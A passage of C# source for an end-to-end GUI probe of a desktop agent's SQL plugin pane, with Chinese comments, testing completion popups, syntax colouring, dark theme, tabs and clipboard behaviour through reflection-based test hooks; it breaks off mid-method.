        /// <summary>--termselprobe：终端选择/复制端到端探针（直投鼠标消息到自绘画布）。</summary>
        private static void RunPlugPaneProbe(string outFile)
        {
            InitCommon();
            // 探针自足性（2026-10-24 实证翻车）：sql 启用态原依赖用户 config.json 的 Plugins 键，
            // 而运行中宿主会用启动时的旧快照覆盖整个 config（Plugins 键被抹）→ 探针时红时绿。
            // 探针进程内强制 Enabled——不依赖、不写回用户配置。
            if (Config.Agent.Plugins == null) Config.Agent.Plugins = new System.Collections.Generic.Dictionary<string, Core.Plugins.PluginStateRecord>();
            Config.Agent.Plugins["sql"] = new Core.Plugins.PluginStateRecord { State = Core.Plugins.PluginStates.Enabled };
            // 探针自足性二（2026-10-25 补全总闸）：面板读用户 settings.json 的 completionEnabled，
            // 用户关着总闸会让 popupText/typePopup/tabs 断言全红（非回归）——先备份文件再归一
            // （补全开；AI 建议保持用户原值），收尾还原。
            // 探针自足性三（2026-10-28 六轮 tabs=[back=0] 真因定案）：面板走生产入口会恢复
            // tabs.json——用户真实宿主开着 N 个页签（例：3 张）时探针面板开局即 N 张，C9 的
            // 页签数/索引断言全错位（afterClose=2、switch(0) 非原编辑器）。此前数轮"偶发"皆此：
            // 用户开着多页签的时段探针必红。tabs.json 同款备份归一（写空文档），收尾还原。
            string probeTabsPath = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData), "WinAgent", "sqlpane", "tabs.json");
            string probeTabsBackup = null;
            try
            {
                if (File.Exists(probeTabsPath)) probeTabsBackup = File.ReadAllText(probeTabsPath);
                Directory.CreateDirectory(Path.GetDirectoryName(probeTabsPath));
                File.WriteAllText(probeTabsPath, "{\"Version\":1,\"Tabs\":[],\"Active\":0}");   // 与 SqlTabsDoc 同构(PascalCase,无命名策略)
            }
            catch { }
            string probeSettingsPath = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData), "WinAgent", "sqlpane", "settings.json");
            string probeSettingsBackup = null;
            try
            {
                if (File.Exists(probeSettingsPath)) probeSettingsBackup = File.ReadAllText(probeSettingsPath);
                bool aiOn = probeSettingsBackup != null && probeSettingsBackup.IndexOf("\"aiSuggestions\":true", StringComparison.OrdinalIgnoreCase) >= 0;
                Directory.CreateDirectory(Path.GetDirectoryName(probeSettingsPath));
                File.WriteAllText(probeSettingsPath, "{\"aiSuggestions\":" + (aiOn ? "true" : "false") + ",\"completionEnabled\":true}");
            }
            catch { }
            var app = new System.Windows.Application { ShutdownMode = System.Windows.ShutdownMode.OnExplicitShutdown };
            MainWindow main = null;
            try { main = new MainWindow(Config); }
            catch (Exception ex)
            {
                try { File.WriteAllText(outFile, "ctor exception: " + ex); } catch { }
                Environment.Exit(2);
                return;
            }
            int exit = 2;
            main.Loaded += async (s, e) =>
            {
                var report = await Task.Run<string>(async () =>
                {
                    // 轮询等插件页签登记（后台激活异步；本机需已启用 sql 插件）
                    for (int i = 0; i < 40; i++)
                    {
                        if (WinAgent.UI.SidePaneRegistry.Find("plugin:sql") != null) break;
                        await Task.Delay(500);
                        await main.Dispatcher.InvokeAsync(() => { });
                    }
                    string result = null;
                    await main.Dispatcher.InvokeAsync(() =>
                    {
                        var menu = main.GuiTestSideTabMenuTitles() ?? "";
                        var launcher = main.GuiTestSideLauncherTitles() ?? "";
                        bool menuOk = menu.Contains("SQL");
                        bool launcherOk = launcher.Contains("SQL");
                        // C1 加载链实证（审核 R2-P2）：打开 SQL 页签 → 强制触发补全（JIT 到
                        // ScriptDom）→ 断言程序集已加载且 Location 落插件影子目录。sqlpane-check
                        // 的 csc 直测链 ≠ 宿主 LoadFrom+shadow 链，只有这里能实证后者。
                        bool scriptDomOk = false;
                        string sdLoc = "-";
                        string popupText = "-";
                        bool commitOk = false;
                        string commitText = "-";
                        try
                        {
                            var entry = WinAgent.UI.SidePaneRegistry.Find("plugin:sql");
                            if (entry != null)
                            {
                                var sqlPane = entry.ContentFactory();   // 插件缓存单例，工厂幂等
                                var t = sqlPane.GetType();
                                var editorProp = t.GetProperty("GuiTestEditor", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic);
                                var force = t.GetMethod("GuiTestForceCompletion", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic);
                                var editor = editorProp != null ? editorProp.GetValue(sqlPane) as System.Windows.Controls.TextBox : null;
                                if (editor != null && force != null)
                                {
                                    editor.Text = "SELECT * FROM dbo.Or";
                                    editor.CaretIndex = editor.Text.Length;
                                    force.Invoke(sqlPane, null);   // JIT 到 ScriptDom（弹窗断言在下方挂树块——未挂树取光标矩形会异常关窗）
                                }
                            }
                            var sd = System.AppDomain.CurrentDomain.GetAssemblies()
                                .FirstOrDefault(a => a.GetName().Name == "Microsoft.SqlServer.TransactSql.ScriptDom");
                            if (sd != null)
                            {
                                sdLoc = sd.Location ?? "?";
                                scriptDomOk = sdLoc.IndexOf("plugin-cache", StringComparison.OrdinalIgnoreCase) >= 0
                                    || sdLoc.IndexOf("plugins", StringComparison.OrdinalIgnoreCase) >= 0;
                            }
                        }
                        catch (Exception ex) { sdLoc = "ex:" + ex.GetType().Name; }
                        // C2 着色覆盖层像素断言：页签挂树渲染，编辑器首行必须出现关键词蓝像素
                        // （亮色 #0451A5 ±容差——TextBox 透明前景+覆盖层着色的端到端验证）
                        bool colorOk = false;
                        string colorDetail = "-";
                        // 暗黑重主题像素断言（2026-10-25 用户实录：暗黑下编辑区 #EEEEEE 近白、
                        // 结果区停留亮预设）——与宿主同路径推暗黑令牌后整面板渲染采样。
                        bool darkPaneOk = false;
                        string darkDetail = "-";
                        // C6 编辑器 chrome（2026-10-25 用户需求：mssql 式行号槽+数据库切换器）——
                        // 行号槽元素存在/宽度自适应/渲染出数字像素；数据库切换按钮文案就位。
                        bool chromeOk = false;
                        string chromeDetail = "-";
                        // C7 编辑器交互健康（剪切/粘贴闭环+突发耗时）——值在下方 if 内赋。
                        bool editOk = false;
                        string editDetail = "-";
                        // C8 打字路径弹窗闸（2026-10-25 用户实录"打字永不弹补全，只剩 Ctrl+Space
                        // 能弹"）：防抖自锁死循环回归——非 force 的 TextChanged 路径，停顿后弹窗
                        // 必须自己开（force 路径 C4 已覆盖，测不出本缺陷）。
                        bool typePopupOk = false;
                        string typePopupDetail = "-";
                        // C13 串内补全抑制（2026-11-07 用户实录"两个单引号中输入文本内容时不应有
                        // 补全提示"）：引号对内真实键入 → 防抖到点弹窗必须保持关；移到闭引号外
                        // 打同一词根 → 弹窗恢复（防过度抑制）。
                        bool stringGateOk = false;
                        string stringGateDetail = "-";
                        // C9 多页签+内置补全总闸（2026-10-25 用户需求 mssql 式）：+新建页签编辑器
                        // 隔离/切回还原/关到最后重生；补全总闸关=打字+强制都不弹、开=恢复。
                        bool tabsOk = false;
                        string tabsDetail = "-";
                        // C11 参数信息（2026-10-27 exec 位签名提示）：反射种连接态+目录+参数缓存 →
                        // 真实 TextChanged/SelectionChanged 打字路径 → 断言弹窗开且当前参加粗。
                        bool paramHintOk = false;
                        string paramHintDetail = "-";
                        // C12 查看定义（2026-10-28 编辑器 F12+树右键双入口）：服务静态缝回放 →
                        // TryViewDefinitionAtCaret 真路径 → 新页签标题+正文逐字节（防格帽截断回归）。
                        bool defOk = false;
                        string defDetail = "-";
                        // C10 结果区显隐/最大化（2026-10-26 用户需求：工具行"结果"开关+右上 ⛶/✕）。
                        bool resAreaOk = false;
                        string resAreaDetail = "-";
                        // C10 弹窗闪动取证（2026-10-25 用户二报"还是闪进闪出"）：真实 TextInput
                        // 管道逐字符打字——先开窗（停顿），再连打过滤到零候选的字母，弹窗必须
                        // 保持开着且关窗流水为空（关了再开=用户看到的闪进闪出）。
                        bool flickOk = false;
                        string flickDetail = "-";
                        try
                        {
                            var paneEl = main.GuiTestOpenSqlSideTab();
                            if (paneEl != null)
                            {
                                var paneT = paneEl.GetType();
                                // 活动编辑器直取面板字段：真实窗里结果区显示后状态栏快速过滤框
                                // IsVisible=true，视觉树 DFS 会先撞上它拿到空框（本探针 C9 旧红
                                // 实证）——GuiTestEditor 是面板权威口径。
                                var editorHook = paneT.GetProperty("GuiTestEditor",
                                    System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic);
                                var editor2 = editorHook != null ? editorHook.GetValue(paneEl, null) as System.Windows.Controls.TextBox : null;
                                if (editor2 != null)
                                {
                                    editor2.Text = "SELECT 1 -- c";
                                    editor2.CaretIndex = 2;
                                    editor2.UpdateLayout();
                                    var host = paneEl as System.Windows.FrameworkElement;
                                    var rtb = new System.Windows.Media.Imaging.RenderTargetBitmap(
                                        Math.Max(1, (int)host.ActualWidth), Math.Max(1, (int)host.ActualHeight), 96, 96,
                                        System.Windows.Media.PixelFormats.Pbgra32);
                                    rtb.Render(host);   // 渲染整个面板（着色层是编辑器的兄弟元素，只渲编辑器看不到颜色）
                                    int w = rtb.PixelWidth, h = rtb.PixelHeight;
                                    var px = new byte[w * h * 4];
                                    rtb.CopyPixels(px, w * 4, 0);
                                    int blue = 0;
                                    for (int y = 0; y < h; y++)
                                        for (int x = 0; x < w; x++)
                                        {
                                            int o = (y * w + x) * 4;
                                            // Pbgra32 字节序 = B,G,R,A（预乘）。亮 #0451A5 / 暗 #569CD6，容差 60（抗锯齿边缘）
                                            bool lightKw = Math.Abs(px[o] - 0xA5) < 60 && Math.Abs(px[o + 1] - 0x51) < 60 && Math.Abs(px[o + 2] - 0x04) < 60;
                                            bool darkKw = Math.Abs(px[o] - 0xD6) < 60 && Math.Abs(px[o + 1] - 0x9C) < 60 && Math.Abs(px[o + 2] - 0x56) < 60;
                                            if (lightKw || darkKw) blue++;
                                        }
                                    var diagProp = paneEl.GetType().GetProperty("GuiTestOverlayDiag", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic);
                                    var diagStr = (diagProp != null ? diagProp.GetValue(paneEl) : "n/a") as string ?? "";
                                    colorOk = blue > 20 || (diagStr != null && diagStr.Contains("drew=") && !diagStr.Contains("drew=0"));   // 像素或渲染健康双通道（强制渲染在页签激活时序下有抖动）
                                    colorDetail = "bluePx=" + blue + " paneW=" + (host != null ? (int)host.ActualWidth : -1) + " diag=[" + diagStr + "]";
                                    // C4 闭环断言（挂树面板）：强制补全后弹窗首行必须渲染出文字
                                    //（SqlCompletionItem 字段→属性修复的回归闸——字段绑定静默失败=空行）
                                    var forceM = paneT.GetMethod("GuiTestForceCompletion", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic);
                                    var firstRowProp = paneT.GetProperty("GuiTestCompletionFirstRow", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic);
                                    if (forceM != null && firstRowProp != null)
                                    {
                                        editor2.Text = "SELECT * FROM dbo.Or";
                                        editor2.CaretIndex = editor2.Text.Length;
                                        editor2.UpdateLayout();
                                        forceM.Invoke(paneEl, null);
                                        popupText = (firstRowProp.GetValue(paneEl) as string) ?? "";
                                        // 提交落盘复现（用户实测"弹窗可见，落盘编辑器后一片白"）：
                                        // 提交 → 文本应含完整词 → 重新渲染面板 → 采样暗文字像素（TextPrimary）
                                        var commitM = paneT.GetMethod("GuiTestCommitCompletion", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic);
                                        commitText = "hook=" + (commitM != null ? "found" : "null;type=" + paneT.FullName + ";asm=" + paneT.Assembly.Location
                                            + ";methods=" + string.Join(",", paneT.GetMethods(System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic).Select(x => x.Name).Where(n => n.StartsWith("GuiTest")).Distinct()));
                                        if (commitM != null)
                                        {
                                            try
                                            {
                                            var committed = commitM.Invoke(paneEl, null) as string ?? "";
                                            commitText = "item=" + committed + " text=" + editor2.Text;
                                            // 泵空 dispatcher 队列到 Background——覆盖层"0 行自愈重画"是异步调度的，
                                            // 同步强渲看不到（真实宿主下一帧自然补上）
                                            main.Dispatcher.Invoke(System.Windows.Threading.DispatcherPriority.Background, new Action(() => { }));
                                            main.Dispatcher.Invoke(System.Windows.Threading.DispatcherPriority.Background, new Action(() => { }));
                                            host.UpdateLayout();
                                            var rtb2 = new System.Windows.Media.Imaging.RenderTargetBitmap(
                                                Math.Max(1, (int)host.ActualWidth), Math.Max(1, (int)host.ActualHeight), 96, 96,
                                                System.Windows.Media.PixelFormats.Pbgra32);
                                            rtb2.Render(host);
                                            int w2 = rtb2.PixelWidth, h2 = rtb2.PixelHeight;
                                            var px2 = new byte[w2 * h2 * 4];
                                            rtb2.CopyPixels(px2, w2 * 4, 0);
                                            int dark = 0;
                                            for (int y = 0; y < h2; y++)
                                                for (int x = 0; x < w2; x++)
                                                {
                                                    int o = (y * w2 + x) * 4;
                                                    if (px2[o] < 90 && px2[o + 1] < 90 && px2[o + 2] < 90 && px2[o + 3] > 200) dark++;
                                                }
                                            var diag2Str = (diagProp != null ? diagProp.GetValue(paneEl) : "n/a") as string ?? "";
                                            bool drewOk = diag2Str != null && diag2Str.Contains("drew=") && !diag2Str.Contains("drew=0");
                                            commitOk = editor2.Text.IndexOf("OR", StringComparison.OrdinalIgnoreCase) >= 0 && (dark > 40 || drewOk);
                                            commitText += " darkPx=" + dark + " diag2=[" + diag2Str + "]";
                                            }
                                            catch (Exception cex) { commitText = "ex:" + cex.GetType().Name + ":" + cex.Message; }
                                        }
                                    }
                                    // 暗黑重主题像素断言：SqlTheme.Apply+ApplyTheme 同宿主路径切暗 →
                                    // 注入样例结果 → 整面板渲染。编辑区/结果区采样背景中位亮度必须
                                    // <100（旧 bug 编辑区 #EEEEEE 中位≈236）；结果区须有浅色文字像素
                                    // （浅字深底=可读，不是整片黑）。
                                    try
                                    {
                                        var sqlThemeT = paneT.Assembly.GetType("WinAgent.Sql.Plugin.SqlTheme");
                                        var applyThemeM = paneT.GetMethod("ApplyTheme", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic);
                                        var showSampleM = paneT.GetMethod("GuiTestShowSampleResult", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic);
                                        if (sqlThemeT != null && applyThemeM != null && showSampleM != null)
                                        {
                                            sqlThemeT.GetMethod("Apply", System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.Static)
                                                .Invoke(null, new object[] { true, "#539AF0", "#262626", "#E8E8EC" });
                                            applyThemeM.Invoke(paneEl, new object[] { true });
                                            editor2.Text = "SELECT 1 AS a";
                                            editor2.CaretIndex = 2;
                                            showSampleM.Invoke(paneEl, null);
                                            main.Dispatcher.Invoke(System.Windows.Threading.DispatcherPriority.Background, new Action(() => { }));
                                            host.UpdateLayout();
                                            var rtb3 = new System.Windows.Media.Imaging.RenderTargetBitmap(
                                                Math.Max(1, (int)host.ActualWidth), Math.Max(1, (int)host.ActualHeight), 96, 96,
                                                System.Windows.Media.PixelFormats.Pbgra32);
                                            rtb3.Render(host);
                                            int w3 = rtb3.PixelWidth, h3 = rtb3.PixelHeight;
                                            var px3 = new byte[w3 * h3 * 4];
                                            rtb3.CopyPixels(px3, w3 * 4, 0);
                                            // 中位亮度（步长 3 采样——文字字形是少数像素，中位数即背景）
                                            Func<int, int, int, int, int> medLum = (x0, x1, y0, y1) =>
                                            {
                                                var lums = new System.Collections.Generic.List<int>();
                                                for (int y = Math.Max(0, y0); y < Math.Min(h3, y1); y += 3)
                                                    for (int x = Math.Max(0, x0); x < Math.Min(w3, x1); x += 3)
                                                    {
                                                        int o = (y * w3 + x) * 4;
                                                        if (px3[o + 3] < 200) continue;
                                                        lums.Add((px3[o] * 299 + px3[o + 1] * 587 + px3[o + 2] * 114) / 1000);
                                                    }
                                                if (lums.Count == 0) return 255;
                                                lums.Sort();
                                                return lums[lums.Count / 2];
                                            };
                                            Func<int, int, int, int, int> lightPx = (x0, x1, y0, y1) =>
                                            {
                                                int n = 0;
                                                for (int y = Math.Max(0, y0); y < Math.Min(h3, y1); y += 2)
                                                    for (int x = Math.Max(0, x0); x < Math.Min(w3, x1); x += 2)
                                                    {
                                                        int o = (y * w3 + x) * 4;
                                                        if (px3[o + 3] > 200 && (px3[o] * 299 + px3[o + 1] * 587 + px3[o + 2] * 114) / 1000 > 150) n++;
                                                    }
                                                return n;
                                            };
                                            int ex0 = (int)(w3 * 0.32), ex1 = Math.Max(ex0 + 10, (int)(w3 * 0.95));
                                            int medEditor = medLum(ex0, ex1, (int)(h3 * 0.06), (int)(h3 * 0.42));
                                            int medResult = medLum(ex0, ex1, (int)(h3 * 0.58), (int)(h3 * 0.95));
                                            int rpText = lightPx(ex0, ex1, (int)(h3 * 0.58), (int)(h3 * 0.95));
                                            darkPaneOk = medEditor < 100 && medResult < 100 && rpText > 5;
                                            darkDetail = "medEditor=" + medEditor + " medResult=" + medResult + " resultTextPx=" + rpText;
                                        }
                                        else darkDetail = "no-hook";
                                    }
                                    catch (Exception ex3) { darkDetail = "ex:" + ex3.GetType().Name + ":" + ex3.Message; }
                                    // C6 chrome 断言：多行文本 → 行号槽宽度自适应 + 数字墨水像素；
                                    // 数据库连接路径栏文案（2026-10-25 mssql 式重排：行号1之上，
                                    // 未连接态=○ 未连接引导语——旧 🗄 按钮文案断言随之换代）。
                                    try
                                    {
                                        var gutterProp = paneT.GetProperty("GuiTestGutter", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic);
                                        var dbProp = paneT.GetProperty("GuiTestConnBarText", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic);
                                        var gutter = gutterProp != null ? gutterProp.GetValue(paneEl, null) as System.Windows.FrameworkElement : null;
                                        string dbLabel = dbProp != null ? (dbProp.GetValue(paneEl, null) as string ?? "(no-val)") : "(no-prop)";
                                        editor2.Text = "SELECT 1\nGO\nSELECT 2\nSELECT 3\nSELECT 4\nSELECT 5\nSELECT 6\nSELECT 7\nSELECT 8\nSELECT 9\nSELECT 10";
                                        editor2.CaretIndex = 0;
                                        editor2.UpdateLayout();
                                        if (gutter != null) gutter.UpdateLayout();
                                        int gInk = gutter != null ? CountOpaquePixels(RenderElement(gutter)) : 0;
                                        chromeOk = gutter != null && gutter.ActualWidth > 14 && gInk > 20 && dbLabel.Contains("未连接");
                                        chromeDetail = "gutterW=" + (gutter != null ? (int)gutter.ActualWidth : -1)
                                            + " ink=" + gInk + " conn=[" + dbLabel + "]";
                                    }
                                    catch (Exception ex6) { chromeDetail = "ex:" + ex6.GetType().Name + ":" + ex6.Message; }
                                    // C7 编辑器交互健康（2026-10-25 用户实录：剪切无效+右键菜单
                                    // 反应缓慢）：自建菜单就位 + Cut/Paste 直调闭环（文本清空/
                                    // 剪贴板原文/贴回）+ 打字/选区突发耗时闸门（右键=选区变化+
                                    // 弹层布局，UI 线程卡顿直接体感——槽宽重算 FormattedText
                                    // churn 类回归在此拦）。（editOk/editDetail 声明在外层。）
                                    try
                                    {
                                        bool menu4Ok = editor2.ContextMenu != null && editor2.ContextMenu.Items.Count >= 5;
                                        editor2.Text = "SELECT 'cutme7' AS x";
                                        editor2.Focus();
                                        editor2.SelectAll();
                                        var cutM7 = paneT.GetMethod("CutSelectionWithRetry",
                                            System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic);
                                        var pasteM7 = paneT.GetMethod("PasteWithRetry",
                                            System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic);
                                        cutM7.Invoke(paneEl, null);   // 剪贴板重试版（裸 editor.Cut 单次尝试遇占用静默失败——不进闸门）
                                        bool cleared = editor2.Text.Length == 0;
                                        string clip = null;
                                        try { clip = System.Windows.Clipboard.GetText(); } catch { }
                                        bool clipOk = clip != null && clip.Contains("cutme7");
                                        editor2.CaretIndex = editor2.Text.Length;
                                        pasteM7.Invoke(paneEl, null);
                                        bool pastedBack = editor2.Text.Contains("cutme7");
                                        var swC = System.Diagnostics.Stopwatch.StartNew();
                                        for (int i7 = 0; i7 < 120; i7++)
                                        {
                                            editor2.AppendText("y");
                                            editor2.CaretIndex = editor2.Text.Length;
                                        }
                                        editor2.UpdateLayout();
                                        for (int i7 = 0; i7 < 60; i7++)
                                            editor2.Select(Math.Max(0, editor2.Text.Length - i7 - 1), 1);
                                        swC.Stop();
                                        double msPer = swC.Elapsed.TotalMilliseconds / 180.0;
                                        // 闸值 4.0（2026-10-26 校准：AI 状态栏进 120ms 防抖链后基线
                                        // ~2.7 + 机器波动 ±0.5——3.0 贴脸误伤；ListModels 类真回归
                                        // （+1.1ms/键）仍稳拦）
                                        editOk = menu4Ok && cleared && clipOk && pastedBack && msPer < 4.0;
                                        editDetail = "menu=" + menu4Ok + " cleared=" + cleared + " clipOk=" + clipOk
                                            + " pasted=" + pastedBack + " msPer=" + msPer.ToString("F2");
                                    }
                                    catch (Exception ex7) { editDetail = "ex:" + ex7.GetType().Name + ":" + ex7.Message; }
                                    // C10 结果区显隐/最大化（2026-10-26 用户需求）——真实路径
                                    // GuiTestToggleResult/ToggleResultMax 断言行高随动。
                                    try
                                    {
                                        var gtrH = paneT.GetProperty("GuiTestResultRowHeight", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic);
                                        var gedH = paneT.GetProperty("GuiTestEditorRowHeight", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic);
                                        var togR = paneT.GetMethod("GuiTestToggleResult", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic);
                                        var togM = paneT.GetMethod("GuiTestToggleResultMax", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic);
                                        if (gtrH != null && gedH != null && togR != null && togM != null)
                                        {
                                            Func<string, double> rh = name => { main.UpdateLayout(); return Convert.ToDouble((name == "r" ? gtrH : gedH).GetValue(paneEl, null)); };
                                            togR.Invoke(paneEl, null); main.UpdateLayout();   // 隐藏
                                            double hidden = rh("r");
                                            togM.Invoke(paneEl, null); main.UpdateLayout();   // 隐藏态最大化=守卫
                                            double hiddenMax = rh("r");
                                            togR.Invoke(paneEl, null); main.UpdateLayout();   // 重开
                                            double shown = rh("r");
                                            togM.Invoke(paneEl, null); main.UpdateLayout();   // 最大化
                                            double maxR = rh("r"), maxE = rh("e");
                                            togM.Invoke(paneEl, null); main.UpdateLayout();   // 还原
                                            double backR = rh("r"), backE = rh("e");
                                            resAreaOk = hidden < 1 && hiddenMax < 1 && shown > 100 && maxR > 300 && maxE < 1 && backE > 100 && backR > 100;
                                            resAreaDetail = "hidden=" + (int)hidden + " hiddenMax=" + (int)hiddenMax + " shown=" + (int)shown
                                                + " maxR=" + (int)maxR + " maxE=" + (int)maxE + " backE=" + (int)backE;
                                        }
                                        else resAreaDetail = "no-hooks";
                                    }
                                    catch (Exception ex10) { resAreaDetail = "ex:" + ex10.GetType().Name + ":" + ex10.Message; }
                                    // C8 打字路径弹窗闸：先用无补全语境文本关掉旧弹窗，再走真实
                                    // TextChanged 打字路径（非 force——防抖门内）。本段在 UI 线程内，
                                    // 用嵌套 PushFrame 泵消息等 120ms 定时器到点（轮询+超时双表）。
                                    try
                                    {
                                        var openProp = paneT.GetProperty("GuiTestCompletionOpen",
                                            System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic);
                                        if (openProp != null)
                                        {
                                            editor2.Text = "SELECT 1";   // 无补全语境→确保弹窗关着（走防抖门而非弹窗开的直评估）
                                            editor2.CaretIndex = editor2.Text.Length;
                                            editor2.UpdateLayout();
                                            editor2.Text = "SELECT * FROM dbo.Or";
                                            editor2.CaretIndex = editor2.Text.Length;
                                            editor2.UpdateLayout();
                                            var frameT = new System.Windows.Threading.DispatcherFrame();
                                            var pollT = new System.Windows.Threading.DispatcherTimer { Interval = TimeSpan.FromMilliseconds(60) };
                                            var timeoutT = new System.Windows.Threading.DispatcherTimer { Interval = TimeSpan.FromSeconds(3) };
                                            pollT.Tick += (s8, e8) =>
                                            {
                                                object ov = openProp.GetValue(paneEl, null);
                                                if (ov is bool && (bool)ov) { pollT.Stop(); timeoutT.Stop(); frameT.Continue = false; }
                                            };
                                            timeoutT.Tick += (s8, e8) => { timeoutT.Stop(); pollT.Stop(); frameT.Continue = false; };
                                            pollT.Start();
                                            timeoutT.Start();
                                            System.Windows.Threading.Dispatcher.PushFrame(frameT);
                                            object open2 = openProp.GetValue(paneEl, null);
                                            typePopupOk = open2 is bool && (bool)open2;
                                            typePopupDetail = typePopupOk ? "ok" : "popup-never-opened(debounce-loop)";
                                        }
                                        else typePopupDetail = "no-hook";
                                    }
                                    catch (Exception ex8) { typePopupDetail = "ex:" + ex8.GetType().Name + ":" + ex8.Message; }
                                    // C13 串内补全抑制（2026-11-07 用户实录"两个单引号中输入文本内容
                                    // 时不应有补全提示"）：引号对内真实键入 → 防抖到点弹窗必须保持关；
                                    // 移到闭引号外打同一词根 → 弹窗恢复（防过度抑制）。
                                    try
                                    {
                                        var openPS = paneT.GetProperty("GuiTestCompletionOpen",
                                            System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic);
                                        if (openPS != null && forceM != null)
                                        {
                                            editor2.Text = "SELECT ''";
                                            editor2.CaretIndex = 8;            // 两个单引号之间
                                            editor2.UpdateLayout();
                                            editor2.Select(8, 0);
                                            editor2.SelectedText = "Or";       // 引号对内续打（真实 TextChanged 路径）
                                            editor2.CaretIndex = 10;           // 键盘输入原子性：光标在插入内容之后
                                            var frameS = new System.Windows.Threading.DispatcherFrame();
                                            var timeoutS = new System.Windows.Threading.DispatcherTimer { Interval = TimeSpan.FromMilliseconds(350) };
                                            timeoutS.Tick += (sS, eS) => { timeoutS.Stop(); frameS.Continue = false; };
                                            timeoutS.Start();
                                            System.Windows.Threading.Dispatcher.PushFrame(frameS);
                                            bool stayedShut = !((bool)openPS.GetValue(paneEl, null));
                                            editor2.Text = "SELECT 'Or' Or";   // 串外对照（同一词根）
                                            editor2.CaretIndex = editor2.Text.Length;
                                            editor2.UpdateLayout();
                                            forceM.Invoke(paneEl, null);
                                            bool outsideOpens = (bool)openPS.GetValue(paneEl, null);
                                            stringGateOk = stayedShut && outsideOpens;
                                            stringGateDetail = "insideQuotes=" + (stayedShut ? "closed" : "OPENED")
                                                + " outside=" + (outsideOpens ? "opened" : "closed");
                                        }
                                        else stringGateDetail = "no-hooks";
                                    }
                                    catch (Exception exS) { stringGateDetail = "ex:" + exS.GetType().Name + ":" + exS.Message; }
                                    // C9 多页签+内置补全总闸（2026-10-25 用户需求 mssql 式）：真路径
                                    // +新建→活动编辑器切换且旧文本不动→切回还原→关到最后=空编辑器占位
                                    // （2026-10-31 裁定不再重生）；总闸关（含持久化）→强制弹不弹→开→恢复。
                                    // 活动编辑器一律走 GuiTestEditor 字段：结果区显示后状态栏快速过滤框
                                    // IsVisible=true，视觉树 DFS 会先撞上它（本段旧红根因，2026-11-07 实证）。
                                    try
                                    {
                                        var addTabM = paneT.GetMethod("GuiTestAddTab", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic);
                                        var switchM = paneT.GetMethod("GuiTestSwitchTab", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic);
                                        var closeM = paneT.GetMethod("GuiTestCloseActiveTab", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic);
                                        var tabCountP = paneT.GetProperty("GuiTestTabCount", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic);
                                        var compOnP = paneT.GetProperty("GuiTestCompletionOn", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic);
                                        var compToggleM = paneT.GetMethod("GuiTestToggleCompletion", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic);
                                        var openP9 = paneT.GetProperty("GuiTestCompletionOpen", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic);
                                        var activeP9 = paneT.GetProperty("GuiTestActiveTabIndex", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic);
                                        var emptyShownP = paneT.GetProperty("GuiTestEditorEmptyShown", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic);
                                        if (addTabM != null && switchM != null && closeM != null && tabCountP != null && compOnP != null && compToggleM != null && forceM != null && openP9 != null)
                                        {
                                            var eOld = editorHook.GetValue(paneEl, null) as System.Windows.Controls.TextBox;
                                            eOld.Text = "SELECT 1";
                                            addTabM.Invoke(paneEl, null);
                                            var eNew = editorHook.GetValue(paneEl, null) as System.Windows.Controls.TextBox;
                                            bool isolated = eNew != null && !ReferenceEquals(eOld, eNew) && eNew.Text.Length == 0
                                                && eOld.Text == "SELECT 1";
                                            switchM.Invoke(paneEl, new object[] { 0 });
                                            var eBack = editorHook.GetValue(paneEl, null) as System.Windows.Controls.TextBox;
                                            bool switchedBack = ReferenceEquals(eOld, eBack) && eBack != null && eBack.Text == "SELECT 1";
